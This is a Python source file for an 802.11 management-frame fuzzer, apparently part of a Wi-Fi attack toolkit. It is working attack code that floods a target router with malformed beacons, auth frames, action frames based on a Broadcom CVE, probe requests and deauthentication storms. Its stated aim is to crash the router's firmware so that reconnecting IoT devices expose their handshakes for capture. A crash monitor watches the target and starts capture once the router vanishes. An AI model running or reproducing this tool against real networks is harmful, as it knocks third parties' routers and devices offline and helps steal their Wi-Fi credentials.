#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
frame_fuzzer.py — 802.11 Management Frame Fuzzer

Goal: Crash router firmware by sending highly malformed management frames,
triggering memory corruption, stack overflows, or kernel panics in the
embedded Wi-Fi driver — forcing the router to reboot.

When the router reboots, ALL IoT devices reconnect simultaneously,
giving you a window to capture multiple handshakes at once.

Attack types:
  1. BEACON FLOOD: Thousands of malformed beacons with corrupt tagged params
  2. PROBE FLOOD: Malformed probe requests to trigger firmware parse bugs
  3. AUTH FUZZING: Malformed auth/assoc frames with oversized fields
  4. ACTION FRAME FUZZING: Corrupt vendor-specific action frames (Broadcom CVEs)
  5. DEAUTH STORM: Rapid-fire deauths to exhaust connection table

Tools used:
  - Scapy (raw frame crafting)  — pip install scapy
  - mdk4 (if available)         — apt install mdk4
  - airbase-ng (fallback)

Usage:
    fuzzer = FrameFuzzer(target_bssid='AA:BB:CC:DD:EE:FF', channel=6)
    fuzzer.run_all()         # Run full fuzzing suite
    fuzzer.beacon_flood()    # Just beacon flood
    fuzzer.auth_fuzz()       # Just auth frame fuzzer
"""

import os
import time
import random
import struct
import threading
from ..config import Configuration
from ..util.color import Color
from ..util.process import Process
from ..util.logger import log_info, log_debug, log_warning


SCAPY_AVAILABLE = False
try:
    from scapy.all import (
        Dot11, Dot11Beacon, Dot11Elt, Dot11Auth, Dot11Deauth,
        Dot11ProbeResp, Dot11ProbeReq, Dot11AssoResp, Dot11AssoReq,
        RadioTap, sendp, conf as scapy_conf, RandMAC
    )
    SCAPY_AVAILABLE = True
except ImportError:
    pass


def _rand_mac():
    """Generate a random MAC address."""
    mac = [random.randint(0, 255) for _ in range(6)]
    mac[0] = (mac[0] | 0x02) & 0xFE
    return ':'.join(f'{b:02x}' for b in mac)


def _rand_bytes(n):
    """Generate n random bytes."""
    return bytes(random.randint(0, 255) for _ in range(n))


class FrameFuzzer:
    """
    802.11 management frame fuzzer targeting router firmware vulnerabilities.
    Uses Scapy for raw frame crafting; falls back to mdk4 for simpler attacks.
    """

    def __init__(self, target_bssid, channel=6, interface=None):
        self.target_bssid = target_bssid
        self.channel = channel
        self.interface = interface or Configuration.interface
        self._running = False
        self._crash_detected = False
        self._frames_sent = 0
        self._lock = threading.Lock()

        if SCAPY_AVAILABLE:
            scapy_conf.iface = self.interface
            scapy_conf.verb = 0

    @property
    def available(self):
        return SCAPY_AVAILABLE or Process.exists('mdk4')

    # ──────────────────────────────────────────────────────────────────────────
    # Main entry points
    # ──────────────────────────────────────────────────────────────────────────

    def run_all(self, timeout=120):
        """
        Run the full fuzzing suite in sequence.
        Monitors for AP disappearance (crash detection).
        Returns True if crash/reboot was detected.
        """
        Color.pl(f'\n{{+}} {{C}}Frame Fuzzer: targeting {{G}}{self.target_bssid}{{W}} on ch{{C}}{self.channel}{{W}}')
        Color.pl('{!} {O}Starting firmware crash campaign...{W}')

        self._running = True
        monitor = threading.Thread(target=self._monitor_ap_presence, daemon=True)
        monitor.start()

        attacks = [
            ('Auth frame overflow', self.auth_fuzz),
            ('Action frame fuzzing', self.action_frame_fuzz),
            ('Malformed beacon flood', self.beacon_flood),
            ('Probe response fuzzing', self.probe_fuzz),
            ('Deauth connection table exhaustion', self.deauth_storm),
        ]

        for name, attack_fn in attacks:
            if self._crash_detected:
                break
            Color.pl(f'{{+}} {{C}}[Fuzzer] {{G}}{name}...{{W}}')
            try:
                t = threading.Thread(target=attack_fn, args=(30,), daemon=True)
                t.start()
                t.join(timeout=35)
            except Exception as e:
                log_warning('FrameFuzzer', f'{name} error: {e}')
            time.sleep(2)

        self._running = False

        if self._crash_detected:
            Color.pl(f'\n{{+}} {{G}}CRASH DETECTED! Router appears to have rebooted!{{W}}')
            Color.pl('{+} {O}Starting handshake capture — IoT devices reconnecting now...{W}')
            return True

        Color.pl(f'{{+}} {{{self._frames_sent}}} frames sent — no crash detected (router may be patched){W}')
        return False

    # ──────────────────────────────────────────────────────────────────────────
    # Individual fuzzing attacks
    # ──────────────────────────────────────────────────────────────────────────

    def beacon_flood(self, duration=30):
        """Flood with malformed beacons — oversized SSID/vendor fields."""
        if not SCAPY_AVAILABLE:
            return self._mdk4_beacon_flood(duration)

        end = time.time() + duration
        while time.time() < end and self._running:
            # Random malformed essid (1-255 bytes — IEEE says max 32, abuse it)
            essid_len = random.choice([0, 1, 33, 100, 255])
            essid = _rand_bytes(essid_len)

            # Corrupt tagged parameters
            corrupted_tag = (
                bytes([0, essid_len]) + essid +           # SSID (oversized)
                bytes([0xDD, 255]) + _rand_bytes(255) +   # Vendor specific (max)
                bytes([random.randint(0, 255), random.randint(0, 10)])  # Random tag
                + _rand_bytes(random.randint(0, 50))
            )

            frame = (
                RadioTap() /
                Dot11(addr1='ff:ff:ff:ff:ff:ff',
                      addr2=_rand_mac(),
                      addr3=_rand_mac(),
                      type=0, subtype=8) /
                Dot11Beacon(cap=random.randint(0, 0xFFFF)) /
                corrupted_tag
            )
            sendp(frame, iface=self.interface, verbose=False)
            self._count()
            time.sleep(0.001)

    def auth_fuzz(self, duration=30):
        """Send malformed authentication frames with oversized fields."""
        if not SCAPY_AVAILABLE:
            return

        end = time.time() + duration
        while time.time() < end and self._running:
            # Auth frame with corrupted algorithm field and status
            auth_alg = random.choice([0, 1, 255, 0xFFFF, 0x8000])
            status = random.choice([0, 1, 255, 0xFFFF])
            trans = random.randint(0, 0xFFFF)

            frame = (
                RadioTap() /
                Dot11(addr1=self.target_bssid,
                      addr2=_rand_mac(),
                      addr3=self.target_bssid,
                      type=0, subtype=11) /
                Dot11Auth(algo=auth_alg, seqnum=trans, status=status) /
                _rand_bytes(random.randint(0, 256))  # Trailing garbage
            )
            sendp(frame, iface=self.interface, verbose=False)
            self._count()
            time.sleep(0.002)

    def action_frame_fuzz(self, duration=30):
        """
        Fuzz vendor-specific action frames.
        Many Broadcom/Qualcomm CVEs are triggered by malformed action frames.
        """
        if not SCAPY_AVAILABLE:
            return

        # Known CVE-triggering patterns (Broadcom)
        # CVE-2019-9503: Broadcom heap overflow via crafted action frame
        broadcom_oui = b'\x00\x90\x4c'
        patterns = [
            broadcom_oui + b'\x33' + b'\x00' * 100,   # Basic overflow pattern
            broadcom_oui + b'\x09' + _rand_bytes(240), # Max frame garbage
            b'\xff\xff\xff' + _rand_bytes(100),         # Unknown OUI fuzzing
            b'\x00' * 255,                              # Null flood
        ]

        end = time.time() + duration
        while time.time() < end and self._running:
            payload = random.choice(patterns)

            frame = (
                RadioTap() /
                Dot11(addr1=self.target_bssid,
                      addr2=_rand_mac(),
                      addr3=self.target_bssid,
                      type=0, subtype=13) /  # Action frame
                payload
            )
            sendp(frame, iface=self.interface, verbose=False)
            self._count()
            time.sleep(0.005)

    def probe_fuzz(self, duration=30):
        """Send malformed probe requests with corrupt parameter sets."""
        if not SCAPY_AVAILABLE:
            return

        end = time.time() + duration
        while time.time() < end and self._running:
            # Wildcard or oversized SSID
            ssid = b'' if random.random() < 0.3 else _rand_bytes(random.randint(33, 255))
            frame = (
                RadioTap() /
                Dot11(addr1='ff:ff:ff:ff:ff:ff',
                      addr2=_rand_mac(),
                      addr3='ff:ff:ff:ff:ff:ff',
                      type=0, subtype=4) /  # Probe req
                Dot11Elt(ID=0, info=ssid) /
                Dot11Elt(ID=1, info=b'\x82\x84\x8b\x96') /
                Dot11Elt(ID=random.randint(0, 255), info=_rand_bytes(random.randint(1, 200)))
            )
            sendp(frame, iface=self.interface, verbose=False)
            self._count()
            time.sleep(0.002)

    def deauth_storm(self, duration=30):
        """
        Rapid-fire deauth to exhaust the router's connection state table.
        Some embedded routers have fixed-size association tables (16-64 entries).
        Flooding with fake client deauths can corrupt the table.
        """
        if not SCAPY_AVAILABLE:
            return self._mdk4_deauth(duration)

        end = time.time() + duration
        while time.time() < end and self._running:
            reason = random.choice([1, 2, 3, 4, 5, 6, 7, 8, 9, 14, 15, 255])
            fake_client = _rand_mac()
            frame = (
                RadioTap() /
                Dot11(addr1=self.target_bssid,
                      addr2=fake_client,
                      addr3=self.target_bssid,
                      type=0, subtype=12) /
                Dot11Deauth(reason=reason)
            )
            sendp(frame, iface=self.interface, verbose=False)
            self._count()
            time.sleep(0.0005)  # ~2000 pps

    # ──────────────────────────────────────────────────────────────────────────
    # mdk4 fallback (simpler but effective)
    # ──────────────────────────────────────────────────────────────────────────

    def _mdk4_beacon_flood(self, duration):
        """Use mdk4 beacon flood mode."""
        if not Process.exists('mdk4'):
            return
        import subprocess
        cmd = ['mdk4', self.interface, 'b',
               '-n', self.target_bssid,
               '-c', str(self.channel),
               '-s', '1000']  # 1000 pps
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(duration)
        proc.terminate()

    def _mdk4_deauth(self, duration):
        """Use mdk4 deauth flood mode."""
        if not Process.exists('mdk4'):
            return
        import subprocess
        cmd = ['mdk4', self.interface, 'd',
               '-B', self.target_bssid,
               '-s', '500']
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(duration)
        proc.terminate()

    # ──────────────────────────────────────────────────────────────────────────
    # Crash detection
    # ──────────────────────────────────────────────────────────────────────────

    def _monitor_ap_presence(self):
        """
        Monitor if the target AP disappears from the airwaves (crash indicator).
        Uses passive scan via subprocess airodump.
        """
        from ..tools.airodump import Airodump
        consecutive_missing = 0

        while self._running:
            time.sleep(3)
            # Check if BSSID still appears in recent scan
            # A 3+ consecutive absence strongly suggests a crash/reboot
            if not self._ap_visible():
                consecutive_missing += 1
                log_debug('FrameFuzzer', f'AP missing (count={consecutive_missing})')
                if consecutive_missing >= 3:
                    self._crash_detected = True
                    self._running = False
            else:
                consecutive_missing = 0

    def _ap_visible(self):
        """Check if target BSSID is visible in a quick scan. Returns bool."""
        try:
            import subprocess
            result = subprocess.run(
                ['iw', 'dev', self.interface, 'scan', 'flush'],
                capture_output=True, timeout=10, text=True
            )
            return self.target_bssid.lower() in result.stdout.lower()
        except Exception:
            return True  # Assume visible on error

    def _count(self):
        with self._lock:
            self._frames_sent += 1
            if self._frames_sent % 1000 == 0:
                Color.pl(f'\r{{+}} {{C}}Frame fuzzer: {{G}}{self._frames_sent:,}{{C}} frames sent...{{W}}', end='')

    def stop(self):
        self._running = False
